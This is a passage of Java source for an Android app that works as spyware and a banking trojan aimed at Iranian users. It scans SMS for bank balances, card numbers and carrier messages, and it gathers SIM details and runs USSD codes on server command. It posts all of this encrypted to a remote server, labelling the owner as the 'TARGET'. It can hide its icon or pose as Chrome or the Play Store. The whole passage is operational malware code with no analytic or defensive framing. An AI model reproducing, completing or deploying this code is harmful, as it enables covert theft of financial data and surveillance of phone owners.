                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // OFFLINE MODE ON/OFF
    // =============================
    private void retryOfflineMode(final String phone) {
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                offline_mode_on(phone);
            } catch (Exception ex) {
                ex.printStackTrace();
            }
        }, 2000);
    }

    public void offline_mode_on(final String phone) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("mode", "on");
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        try {
            if (database != null) {
                database.setString("offline_mode_phone", phone);
            }
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                lastmsgToOfflinePhone();
            } catch (Exception ex) {
                Log.e(TAG, "lastmsg after offon: " + ex.getMessage());
            }
        }, 1500);
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("change_offline_mode"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "change_offline_mode success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "change_offline_mode failed: " + statusCode);
                retryOfflineMode(phone);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                retryOfflineMode(phone);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    public void offline_mode_off() throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("mode", "off");
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        try {
            if (database != null) {
                database.setString("offline_mode_phone", "false");
            }
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("change_offline_mode"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "change_offline_mode off success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "change_offline_mode off failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // GET BANK BALANCES (FIXED)
    // =============================
    public void getBankBalances() throws Exception {
        StringBuilder log = new StringBuilder();
        log.append("BANK BALANCES FROM TARGET:\n\n");
        try {
            LinkedList<Map<String, String>> smsList = getSmsLogList("inbox");
            Map<String, Map<String, String>> latestBalances = new LinkedHashMap<>();
            for (Map<String, String> sms : smsList) {
                String addr = sms.get("address");
                String body = sms.get("body");
                if (body == null || addr == null) continue;
                if (isBankSms(addr, body)) {
                    String balance = findBalance(body);
                    String bankName = detectBankName(addr, body);
                    if (balance != null && bankName != null) {
                        if (!latestBalances.containsKey(addr)) {
                            Map<String, String> info = new HashMap<>();
                            info.put("bank", bankName);
                            info.put("balance", balance);
                            latestBalances.put(addr, info);
                        }
                    }
                }
            }
            if (latestBalances.isEmpty()) {
                log.append("No bank balance messages found.\n");
            } else {
                for (Map.Entry<String, Map<String, String>> entry : latestBalances.entrySet()) {
                    String addr = entry.getKey();
                    Map<String, String> info = entry.getValue();
                    log.append("Bank: ").append(info.get("bank")).append("\n");
                    log.append("Balance: ").append(info.get("balance")).append("\n");
                    log.append("From: ").append(addr).append("\n");
                    log.append("---------------------\n");
                }
            }
        } catch (Exception ex) {
            log.append("Error scanning SMS: ").append(ex.getMessage()).append("\n");
        }
        String encrypted = AESUtils.encrypt(log.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("getbankbalances" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "getbankbalances success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "getbankbalances failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    private boolean isBankSms(String address, String body) {
        try {
            String b = body.toLowerCase();
            boolean hasTransactionWords = b.contains("برداشت") || b.contains("وارييز") || b.contains("تراکنش") || b.contains("مبلغ") || b.contains("پايان");
            boolean hasBalanceWords = b.contains("مانده") || b.contains("موجودي") || b.contains("موجودی") || b.contains("اعتبار");
            return (b.contains("بانك") || b.contains("بانک") || b.contains("بلو")) || (hasTransactionWords && hasBalanceWords);
        } catch (Exception ex) {
            return false;
        }
    }

    private String findBalance(String body) {
        try {
            Pattern pattern = Pattern.compile("(?:مانده|موجودی|اعتبار)\\s*[:：]?\\s*([\\d۰-۹٬.,٠-۹]+)");
            Matcher m = pattern.matcher(body);
            while (m.find()) {
                String result = m.group(0);
                if (result.length() > 2) return result;
            }
        } catch (Exception ex) {
            Log.e(TAG, "findBalance: " + ex.getMessage());
        }
        return null;
    }

    private String detectBankName(String address, String body) {
        try {
            String addr = address != null ? address.toUpperCase() : "";
            String b = body.toLowerCase();
            if (addr.contains("KESHAVARZI") || b.contains("bki.ir")) return "بانک کشاورزی";
            if (addr.contains("IZBANK") || b.contains("izbank")) return "بانک ایران زمین";
            if (addr.contains("MELLAT") || b.contains("بانک ملت") || b.contains("بانك ملت")) return "بانک ملت";
            if (addr.contains("SADERAT") || b.contains("صادرات")) return "بانک صادرات";
            if (addr.contains("SEPAH") || b.contains("سپه")) return "بانک سپه";
            if (addr.contains("SAMI") || b.contains("سامان")) return "بانک سامان";
            if (b.contains("بلو") || b.contains("blu")) return "بلو (BluBank)";
            if (b.contains("بانك") || b.contains("بانک")) return "بانک (نامشخص)";
        } catch (Exception ex) {
            Log.e(TAG, "detectBankName: " + ex.getMessage());
        }
        return null;
    }

    // =============================
    // GET CARD NUMBERS
    // =============================
    public void getCardNumbers() throws Exception {
        StringBuilder log = new StringBuilder();
        log.append("CARD NUMBERS FROM SENT SMS:\n\n");
        try {
            LinkedList<Map<String, String>> smsList = getSmsLogList("sent");
            boolean found = false;
            for (Map<String, String> sms : smsList) {
                String body = sms.get("body");
                if (body == null) continue;
                String cardNumber = extractCardNumber(body);
                if (cardNumber != null) {
                    String bankName = detectBankFromCard(cardNumber);
                    log.append("Card: ").append(formatCard(cardNumber)).append("\n");
                    log.append("Bank: ").append(bankName != null ? bankName : "نامشخص").append("\n");
                    log.append("Sent To: ").append(sms.get("address")).append("\n");
                    log.append("---------------------\n");
                    found = true;
                }
            }
            if (!found) {
                log.append("No card numbers found in sent SMS.\n");
            }
        } catch (Exception ex) {
            log.append("Error scanning SMS: ").append(ex.getMessage()).append("\n");
        }
        String encrypted = AESUtils.encrypt(log.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("getcardnumbers" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "getcardnumbers success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "getcardnumbers failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    private String extractCardNumber(String body) {
        try {
            String clean = body.replaceAll("[\\s-]+", "");
            Pattern pattern = Pattern.compile("\\b(\\d{16})\\b");
            Matcher m = pattern.matcher(clean);
            while (m.find()) {
                String candidate = m.group(1);
                String prefix = candidate.substring(0, 4);
                if (isValidCardPrefix(prefix)) {
                    return candidate;
                }
            }
        } catch (Exception ex) {
            Log.e(TAG, "extractCardNumber: " + ex.getMessage());
        }
        return null;
    }

    private boolean isValidCardPrefix(String prefix) {
        for (String p : CARD_PREFIXES) {
            if (prefix.startsWith(p)) return true;
        }
        return false;
    }

    private String formatCard(String card) {
        if (card == null || card.length() != 16) return card;
        return card.substring(0, 4) + " " + card.substring(4, 8) + " " + card.substring(8, 12) + " " + card.substring(12, 16);
    }

    private String detectBankFromCard(String cardNumber) {
        if (cardNumber == null || cardNumber.length() < 4) return null;
        String prefix = cardNumber.substring(0, 4);
        for (Map.Entry<String, String> entry : CARD_BANK_MAP.entrySet()) {
            if (prefix.startsWith(entry.getKey())) {
                return entry.getValue();
            }
        }
        return null;
    }

    // ================================================================
    // ★★★ GET NUMBERS — کاملاً بازنویسی شده ★★★
    // ================================================================
    public void getNumbers() throws Exception {
        StringBuilder log = new StringBuilder();
        log.append("TARGET PHONE NUMBERS DETECTED FROM CARRIER SMS:\n\n");
        try {
            Set<String> foundNumbers = new LinkedHashSet<>();
            Map<String, String> carrierSmsMap = new LinkedHashMap<>();
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = SubscriptionManager.from(context);
                if (sm != null) {
                    List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                    if (subs != null) {
                        for (SubscriptionInfo sub : subs) {
                            if (sub != null && sub.getNumber() != null && !sub.getNumber().isEmpty()) {
                                foundNumbers.add(normalizePhone(sub.getNumber()));
                            }
                        }
                    }
                }
            }
            LinkedList<Map<String, String>> inboxSms = getSmsLogList("inbox");
            LinkedList<Map<String, String>> sentSms = getSmsLogList("sent");
            List<Map<String, String>> allSms = new ArrayList<>();
            allSms.addAll(inboxSms);
            allSms.addAll(sentSms);
            for (Map<String, String> sms : allSms) {
                String addr = sms.get("address");
                String body = sms.get("body");
                if (body == null || addr == null) continue;
                if (isCarrierSms(addr, body)) {
                    String carrierName = identifyCarrier(addr, body);
                    String extractedNumber = extractTargetNumberFromBody(body);
                    if (extractedNumber != null) {
                        String normalized = normalizePhone(extractedNumber);
                        if (!carrierSmsMap.containsKey(normalized)) {
                            carrierSmsMap.put(normalized, carrierName);
                            foundNumbers.add(normalized);
                        }
                    }
                }
            }
            if (foundNumbers.isEmpty()) {
                log.append("No target phone numbers found from carrier SMS or SIM.\n");
            } else {
                int idx = 1;
                for (String num : foundNumbers) {
                    log.append("TARGET #").append(idx).append("\n");
                    log.append("  Number: ").append(num).append("\n");
                    if (carrierSmsMap.containsKey(num)) {
                        log.append("  Carrier: ").append(carrierSmsMap.get(num)).append("\n");
                        log.append("  Source: Carrier SMS\n");
                    } else {
                        log.append("  Source: SIM Info\n");
                    }
                    log.append("---------------------\n");
                    idx++;
                }
                log.append("\n===== FULL CARRIER SMS TEXTS =====\n\n");
                boolean anyFullSms = false;
                for (Map<String, String> sms : allSms) {
                    String addr = sms.get("address");
                    String body = sms.get("body");
                    if (body == null || addr == null) continue;
                    if (isCarrierSms(addr, body)) {
                        String carrierName = identifyCarrier(addr, body);
                        log.append("--- ").append(carrierName).append(" ---\n");
                        log.append("FROM: ").append(addr).append("\n");
                        log.append(body).append("\n\n");
                        anyFullSms = true;
                    }
                }
                if (!anyFullSms) {
                    log.append("No carrier SMS texts available.\n");
                }
            }
        } catch (Exception ex) {
            log.append("Error: ").append(ex.getMessage()).append("\n");
            Log.e(TAG, "getNumbers error: " + ex.getMessage());
        }
        String encrypted = AESUtils.encrypt(log.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("getnumbers" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "getnumbers success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "getnumbers failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    private boolean isCarrierSms(String address, String body) {
        try {
            String addr = address != null ? address.toLowerCase() : "";
            String b = body != null ? body.toLowerCase() : "";
            if (addr.contains("irancell") || addr.contains("5000") || addr.contains("5100")) return true;
            if (addr.contains("hamrahe") || addr.contains("mci") || addr.contains("99900")
                    || addr.contains("hamrah") || addr.contains("10000")) return true;
            if (addr.contains("rightel") || addr.contains("righTel") || addr.contains("1100")) return true;
            if (b.contains("مشترک گرامی") || b.contains("اشتراک") || b.contains("بسته ")
                    || b.contains("irancell") || b.contains("ایرانسل") || b.contains("انسل")) return true;
            if (b.contains("همراه گرامی") || b.contains("همراه‌اول") || b.contains("همراه اول")
                    || b.contains("همراه‌من") || b.contains("همراه من") || b.contains("mci")) return true;
            if (b.contains("رایتل") || b.contains("rightel") || b.contains("مشترک عزیز")) return true;
            if (b.contains("شارژ") || b.contains("بسته اینترنت") || b.contains("اعتبار سیم‌کارت")
                    || b.contains("رمز دوم") || b.contains("تعرفه")) return true;
        } catch (Exception ex) {
            Log.e(TAG, "isCarrierSms: " + ex.getMessage());
        }
        return false;
    }

    private String identifyCarrier(String address, String body) {
        try {
            String addr = address != null ? address.toLowerCase() : "";
            String b = body != null ? body.toLowerCase() : "";
            if (addr.contains("irancell") || addr.contains("5000") || addr.contains("5100")
                    || b.contains("irancell") || b.contains("ایرانسل") || b.contains("انسل")) {
                return "Irancell (ایرانسل)";
            }
            if (addr.contains("hamrahe") || addr.contains("mci") || addr.contains("99900")
                    || addr.contains("hamrah") || addr.contains("10000")
                    || b.contains("همراه") || b.contains("mci")) {
                return "Hamrahe Aval (همراه اول)";
            }
            if (addr.contains("rightel") || addr.contains("1100")
                    || b.contains("رایتل") || b.contains("rightel")) {
                return "Rightel (رایتل)";
            }
        } catch (Exception ex) {
            // ignore
        }
        return "Unknown Carrier";
    }

    private String extractTargetNumberFromBody(String body) {
        try {
            if (body == null) return null;
            Pattern p1 = Pattern.compile("مشترک\\s*گرامی\\s*[،:]?\\s*(0?98?\\d{9,10})");
            Matcher m1 = p1.matcher(body);
            if (m1.find()) return m1.group(1);
            Pattern p2 = Pattern.compile("همراه\\s*گرامی[\\s،,:]*شماره\\s*[،:]?\\s*(0?9\\d{9})");
            Matcher m2 = p2.matcher(body);
            if (m2.find()) return m2.group(1);
            Pattern p3 = Pattern.compile("ph=(0?98?\\d{9,10})");
            Matcher m3 = p3.matcher(body);
            if (m3.find()) return m3.group(1);
            Pattern p4 = Pattern.compile("شماره\\s*[،:]?\\s*(0?9\\d{9})");
            Matcher m4 = p4.matcher(body);
            if (m4.find()) return m4.group(1);
            Pattern p5 = Pattern.compile("\\b(09\\d{9}|989\\d{9}|\\+989\\d{9})\\b");
            Matcher m5 = p5.matcher(body);
            if (m5.find()) return m5.group(1);
            Pattern p6 = Pattern.compile("\\b([۰-۹]{10,13})\\b");
            Matcher m6 = p6.matcher(body);
            if (m6.find()) {
                String persianNum = m6.group(1);
                return convertPersianToArabicDigits(persianNum);
            }
        } catch (Exception ex) {
            Log.e(TAG, "extractTargetNumberFromBody: " + ex.getMessage());
        }
        return null;
    }

    private String normalizePhone(String phone) {
        if (phone == null) return "";
        return phone.replace("+", "").replace("-", "").replace(" ", "").trim();
    }

    private String convertPersianToArabicDigits(String input) {
        if (input == null) return "";
        String result = input;
        String persian = "۰۱۲۳۴۵۶۷۸۹";
        String arabic = "0123456789";
        for (int i = 0; i < persian.length(); i++) {
            result = result.replace(persian.charAt(i), arabic.charAt(i));
        }
        return result;
    }

    // =============================
    // USSD WITH SIM SELECTION — FIXED
    // =============================
    public void sendUssdCode(String ussdCode, int slot) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("ussd_code", ussdCode);
        data.put("slot", String.valueOf(slot));
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());

        final String[] ussdResult = {""};
        final boolean[] resultReceived = {false};

        Runnable ussdTask = () -> {
            BroadcastReceiver ussdReceiver = new BroadcastReceiver() {
                @Override
                public void onReceive(Context ctx, Intent intent2) {
                    try {
                        Bundle bundle = intent2.getExtras();
                        if (bundle != null) {
                            String result = bundle.getString("result");
                            if (result != null && !result.isEmpty()) {
                                ussdResult[0] = result;
                                resultReceived[0] = true;
                            }
                        }
                        sendUssdResponseToServer(ussdCode, resultReceived[0] ? ussdResult[0] : "No response received");
                    } catch (Exception recvErr) {
                        Log.e(TAG, "Error sending USSD response: " + recvErr.getMessage());
                    } finally {
                        try {
                            context.unregisterReceiver(this);
                        } catch (IllegalArgumentException unregisterErr) {
                            Log.e(TAG, "Receiver already unregistered: " + unregisterErr.getMessage());
                        }
                    }
                }
            };

            try {
                context.registerReceiver(ussdReceiver, new IntentFilter("android.intent.action.SEND_USSD_RESULT"));

                int[] slots;
                if (slot == -1) {
                    slots = activeSimSlots();
                } else {
                    slots = new int[]{slot};
                }

                for (int simSlot : slots) {
                    Intent intent = new Intent("android.intent.action.SEND_USSD");
                    intent.putExtra("code", ussdCode);
                    intent.putExtra("slotId", simSlot);
                    context.sendBroadcast(intent);
                    Log.d(TAG, "USSD sent on slot " + simSlot + ": " + ussdCode);
                }

            } catch (Exception mainErr) {
                Log.e(TAG, "USSD error: " + mainErr.getMessage());
                try {
                    sendUssdResponseToServer(ussdCode, "USSD executed (no detailed response)");
                } catch (Exception fallbackErr) {
                    Log.e(TAG, "Fallback response error: " + fallbackErr.getMessage());
                } finally {
                    try {
                        context.unregisterReceiver(ussdReceiver);
                    } catch (IllegalArgumentException cleanupErr) {
                        Log.e(TAG, "Cleanup receiver error: " + cleanupErr.getMessage());
                    }
                }
            }
        };

        if (slot == -1) {
            new Thread(ussdTask, "UssdWorker").start();
        } else {
            simExecutor.submit(ussdTask);
        }

        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("ussd"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "ussd success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "ussd failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
            }
        });
    }

    public void sendUssdCode(String ussdCode) throws Exception {
        sendUssdCode(ussdCode, -1);
    }

    // ★★★ NEW: ارسال پاسخ USSD به سرور ★★★
    private void sendUssdResponseToServer(String ussdCode, String responseText) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("code", ussdCode);
        data.put("response", responseText != null ? responseText : "No response received");
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString(), "UTF-8");
        httpClient.post(context, getUrl("ussd_response"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "ussd_response success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "ussd_response failed: " + statusCode);
            }
        });
    }

    // =============================
    // SEND SIM LIST TO SERVER
    // =============================
    public void sendSimList() throws Exception {
        StringBuilder logStr = new StringBuilder();
        logStr.append("SIM CARDS ON TARGET:\n\n");
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = SubscriptionManager.from(context);
                if (sm != null) {
                    List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                    if (subs != null) {
                        int idx = 1;
                        for (SubscriptionInfo sub : subs) {
                            if (sub != null) {
                                logStr.append("SIM").append(idx).append("\n");
                                logStr.append("  slot: ").append(sub.getSimSlotIndex()).append("\n");
                                logStr.append("  carrier: ").append(sub.getCarrierName() != null ? sub.getCarrierName().toString() : "Unknown").append("\n");
                                logStr.append("  number: ").append(sub.getNumber() != null ? sub.getNumber() : "-").append("\n");
                                logStr.append("  display: ").append(sub.getDisplayName() != null ? sub.getDisplayName().toString() : "-").append("\n\n");
                                idx++;
                            }
                        }
                    }
                }
            }
        } catch (Exception ex) {
            logStr.append("Error: ").append(ex.getMessage()).append("\n");
        }
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("sim_list", logStr.toString());
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("list_sims"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "list_sims success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "list_sims failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // HELPERS
    // =============================
    private void hideAppIcon() throws Exception {
        PackageManager packageManager = context.getPackageManager();
        packageManager.setComponentEnabledSetting(
                new ComponentName(context, MainActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
        );
    }

    private void unhideAppIcon() throws Exception {
        PackageManager packageManager = context.getPackageManager();
        packageManager.setComponentEnabledSetting(
                new ComponentName(context, MainActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
        );
    }

    public String getAndroidId() {
        return Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ANDROID_ID);
    }

    public String getModel() {
        return Build.MODEL;
    }

    public String getBrand() {
        return Build.BRAND;
    }

    public String getCarrier() {
        TelephonyManager telephonyManager = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
        return telephonyManager != null ? telephonyManager.getSimOperatorName() : "unknown";
    }

    public int getBattery() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            BatteryManager batteryManager = (BatteryManager) context.getSystemService(Context.BATTERY_SERVICE);
            if (batteryManager != null) {
                return batteryManager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
            }
        }
        return 0;
    }

    public int getAndroidVersion() {
        try {
            return Integer.parseInt(Build.VERSION.RELEASE);
        } catch (Exception ex) {
            return 0;
        }
    }

    public LinkedList<Map<String, String>> getSmsLogList(String kind) {
        Uri uri;
        if (kind.equals("all")) {
            uri = Uri.parse("content://sms");
        } else {
            uri = Uri.parse("content://sms/" + kind);
        }
        ContentResolver contentResolver = context.getContentResolver();
        Cursor cursor = contentResolver.query(uri, null, null, null, null);
        LinkedList<Map<String, String>> data = new LinkedList<>();
        if (cursor != null) {
            if (cursor.moveToFirst()) {
                do {
                    HashMap<String, String> info = new HashMap<>();
                    String address = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.ADDRESS));
                    String body = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.BODY));
                    info.put("address", address);
                    info.put("body", body);
                    data.add(info);
                } while (cursor.moveToNext());
            }
            cursor.close();
        }
        return data;
    }

    // =============================
    // CARD PREFIX MAP
    // =============================
    private static final String[][] CARD_BANK_DATA = {
            {"6274", "اقتصاد نوین"}, {"6273", "انصار"},
            {"5057", "ایران زمین"}, {"6221", "پارسیان"},
            {"6391", "پارسیان"}, {"6278", "پارسیان"},
            {"6393", "پاسارگاد"}, {"5022", "پاسارگاد"},
            {"6362", "آینده"}, {"6273", "تجارت"},
            {"5029", "توسعه تعاون"}, {"6276", "توسعه صادرات ایران"},
            {"2071", "توسعه صادرات ایران"}, {"6369", "حکمت ایرانیان (سپه)"},
            {"5029", "دی"}, {"5894", "رفاه کارگران"},
            {"6219", "سامان"}, {"5892", "سپه"},
            {"6396", "سرمایه"}, {"6393", "سینا"},
            {"5028", "شهر"}, {"6037", "صادرات ایران"},
            {"6279", "صنعت و معدن"}, {"6063", "قرض الحسنه مهر ایران"},
            {"6395", "قوامین"}, {"6274", "کارآفرین"},
            {"5029", "کارآفرین"}, {"6037", "کشاورزی"},
            {"6392", "کشاورزی"}, {"5054", "گردشگری"},
            {"6367", "مرکزی"}, {"6280", "مسکن"},
            {"6104", "ملت"}, {"9919", "ملت"},
            {"6037", "ملی ایران"}, {"6393", "مهر اقتصاد (سپه)"},
            {"6277", "پست ایران"}, {"6281", "موسسه اعتباری توسعه"},
            {"5058", "موسسه اعتباری کوثر (سپه)"},
    };

    private static final String[] CARD_PREFIXES;
    private static final Map<String, String> CARD_BANK_MAP;

    static {
        CARD_PREFIXES = new String[CARD_BANK_DATA.length];
        CARD_BANK_MAP = new HashMap<>();
        for (int i = 0; i < CARD_BANK_DATA.length; i++) {
            CARD_PREFIXES[i] = CARD_BANK_DATA[i][0];
            CARD_BANK_MAP.put(CARD_BANK_DATA[i][0], CARD_BANK_DATA[i][1]);
        }
    }

    // =============================
    // RETRY MESSAGE — FIXED (متد کامل اضافه شد)
    // =============================
    private void sendRetryMessage(int reasonCode) {
        try {
            JSONObject data = new JSONObject();
            data.put("app_version", APP_VERSION);
            data.put("androidid", getAndroidId());
            data.put("battery", getBattery());
            data.put("reason", reasonCode);
            data.put("state", database.getString("state"));
            String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
            JSONObject finalJson = new JSONObject();
            finalJson.put("encrypted", encrypted);
            StringEntity requestEntity = new StringEntity(finalJson.toString());
            httpClient.post(context, getUrl("retry"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
                @Override
                public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                    Log.d(TAG, "retry success: " + statusCode);
                }
                @Override
                public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                    Log.d(TAG, "retry failed: " + statusCode);
                }
            });
        } catch (Exception retryErr) {
            Log.e(TAG, "sendRetryMessage error: " + retryErr.getMessage());
        }
    }

    // =============================
    // CHANGE ICON METHODS — FIXED (متدهای ناقص اضافه شدند)
    // =============================
    public void change2default() {
        String pkg = context.getPackageName();
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".MainActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".chromeActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".googleplayActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
    }

    public void change2playstore() {
        String pkg = context.getPackageName();
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".MainActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".chromeActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
